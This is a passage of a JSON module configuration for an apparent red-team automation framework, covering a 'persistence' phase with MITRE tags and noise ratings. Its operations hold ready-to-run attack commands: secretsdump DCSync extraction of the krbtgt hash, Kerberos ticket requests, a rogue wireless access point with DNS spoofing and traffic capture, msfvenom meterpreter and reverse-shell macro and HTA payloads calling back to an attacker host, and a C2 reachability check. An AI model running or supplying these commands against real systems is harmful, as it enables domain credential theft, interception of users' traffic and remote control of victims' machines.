              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "getTGT.py",
          "args": [
            "{domain}/{username}:{password}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Ticket Cache Verify",
          "label": "Ticket Cache Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_ticket_cache_verify_klist.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "klist",
          "args": [],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DC Sync Probe",
          "label": "DC Sync Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_dc_sync_probe_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "drsuapi"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DC Sync Exec",
          "label": "DC Sync Exec",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_dc_sync_exec_secretsdump_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "secretsdump.py",
          "args": [
            "{domain}/{username}:{password}@{rhost}",
            "-just-dc-user",
            "krbtgt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Trust Object Pull",
          "label": "Trust Object Pull",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ldaps_persistence_trust_object_pull_ldapsearch.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "ldapsearch",
          "args": [
            "-x",
            "-H",
            "ldap://{rhost}",
            "-D",
            "{username}@{domain}",
            "-w",
            "{password}",
            "-b",
            "DC={domain}",
            "(objectClass=trustedDomain)"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.wireless-rogue-ap",
      "phase": "persistence",
      "label": "WIRELESS ROGUE AP",
      "summary": "Establish and monitor rogue access point footholds",
      "risk": "R3",
      "noise": "high",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0"
        },
        {
          "key": "ssid",
          "type": "text",
          "required": false,
          "default": "TSec-Test"
        },
        {
          "key": "channel",
          "type": "port",
          "required": false,
          "default": "6"
        }
      ],
      "operations": [
        {
          "name": "Rogue AP Start",
          "label": "Rogue AP Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_rogue_ap_start_airbase_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "airbase-ng",
          "args": [
            "-e",
            "{ssid}",
            "-c",
            "{channel}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hostapd Start",
          "label": "Hostapd Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_hostapd_start_hostapd.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "hostapd",
          "args": [
            "-B",
            "/etc/hostapd/hostapd.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "DHCP Service Start",
          "label": "DHCP Service Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_dhcp_service_start_dnsmasq.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "dnsmasq",
          "args": [
            "--conf-file=/etc/dnsmasq.conf",
            "--no-daemon"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Monitor Mode Set",
          "label": "Monitor Mode Set",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_monitor_mode_set_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "{iface}",
            "set",
            "monitor",
            "managed"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Monitor Start Check",
          "label": "Monitor Start Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_monitor_start_check_airmon_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "airmon-ng",
          "args": [
            "start",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Connect Monitor",
          "label": "Client Connect Monitor",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_client_connect_monitor_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}mon",
            "--write",
            "{artifacts}/rogue_capture"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Station List Check",
          "label": "Station List Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_station_list_check_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "{iface}",
            "station",
            "dump"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rogue Traffic Capture",
          "label": "Rogue Traffic Capture",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_rogue_traffic_capture_tcpdump.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-w",
            "{artifacts}/rogue.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "DNS Spoof On Rogue",
          "label": "DNS Spoof On Rogue",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_dns_spoof_on_rogue_dnsspoof.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "dnsspoof",
          "args": [
            "-i",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "AP Interface Verify",
          "label": "AP Interface Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_ap_interface_verify_ip.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "ip",
          "args": [
            "addr",
            "show"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rogue Daemon Verify",
          "label": "Rogue Daemon Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_rogue_daemon_verify_ps.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "ps",
          "args": [
            "aux"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rogue AP Teardown",
          "label": "Rogue AP Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_wireless_rogue_ap_rogue_ap_teardown_airbase_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            }
          ],
          "runner": "script",
          "binary": "airbase-ng",
          "args": [
            "-v",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.macro-autorun-persistence",
      "phase": "persistence",
      "label": "MACRO AUTORUN PERSISTENCE",
      "summary": "Verify document-based autorun persistence vectors",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Macro Regenerate",
          "label": "Macro Regenerate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_macro_regenerate_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "vba"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTA Regenerate",
          "label": "HTA Regenerate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_hta_regenerate_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "hta-psh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Doc Artifact Verify",
          "label": "Doc Artifact Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_doc_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Doc Metadata Verify",
          "label": "Doc Metadata Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_doc_metadata_verify_exiftool.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "exiftool",
          "args": [
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Macro Stream Dump",
          "label": "Macro Stream Dump",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_macro_stream_dump_oledump.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "oledump",
          "args": [
            "-s",
            "4",
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Macro Stream Analyze",
          "label": "Macro Stream Analyze",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_macro_stream_analyze_oledump.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "oledump",
          "args": [
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "VBA Analyze",
          "label": "VBA Analyze",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_vba_analyze_olevba.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "olevba",
          "args": [
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Doc Builder Rebuild",
          "label": "Doc Builder Rebuild",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_doc_builder_rebuild_python3.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "build_macro.py",
            "--lhost",
            "{lhost}",
            "--lport",
            "{lport}",
            "--format",
            "vba",
            "--out",
            "macro_persist.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Doc Hash Snapshot",
          "label": "Doc Hash Snapshot",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_doc_hash_snapshot_sha256sum.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "macro_persist.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Doc String Check",
          "label": "Doc String Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_doc_string_check_strings.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "-n",
            "8",
            "macro_persist.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "C2 Reachability Check",
          "label": "C2 Reachability Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_c2_reachability_check_curl.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "http://{lhost}:{lport}/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Docs Share Placement Check",
          "label": "Docs Share Placement Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_macro_autorun_persistence_docs_share_placement_check_nxc.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{lhost}",
            "--shares"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.persistence-audit",
      "phase": "persistence",
      "label": "PERSISTENCE AUDIT",
      "summary": "Enumerate all persistence locations for coverage verification",
      "risk": "R0",
      "noise": "silent",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "name",
          "type": "text",
          "required": false,
          "default": "tsupd"
        }
      ],
      "operations": [
        {
          "name": "Cron Audit",
          "label": "Cron Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_cron_audit_crontab.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "-l"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Enabled Units Audit",
          "label": "Enabled Units Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_enabled_units_audit_systemctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "list-unit-files",
            "--state=enabled",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Dirs Audit",
          "label": "Cron Dirs Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_cron_dirs_audit_ls.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "/etc/cron.d/",
            "/etc/cron.daily/",
            "/var/spool/cron/crontabs/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Rc Local Audit",
          "label": "Rc Local Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_rc_local_audit_grep.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-c",
            "exec|start",
            "/etc/rc.local"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Profile Dir Audit",
          "label": "Profile Dir Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_profile_dir_audit_ls.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "/etc/profile.d/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Hook Audit",
          "label": "Shell Hook Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_shell_hook_audit_grep.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-rE",
            "source|exec",
            "/etc/bash.bashrc",
            "/etc/profile"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Authorized Keys Audit",
          "label": "Authorized Keys Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_authorized_keys_audit_cat.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "/root/.ssh/authorized_keys"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Timer Audit",
          "label": "Timer Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_timer_audit_systemctl.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "list-timers",
            "--all",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Artifact Reference Audit",
          "label": "Artifact Reference Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_persistence_audit_artifact_reference_audit_grep.txt",
          "inputs": [
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-r",
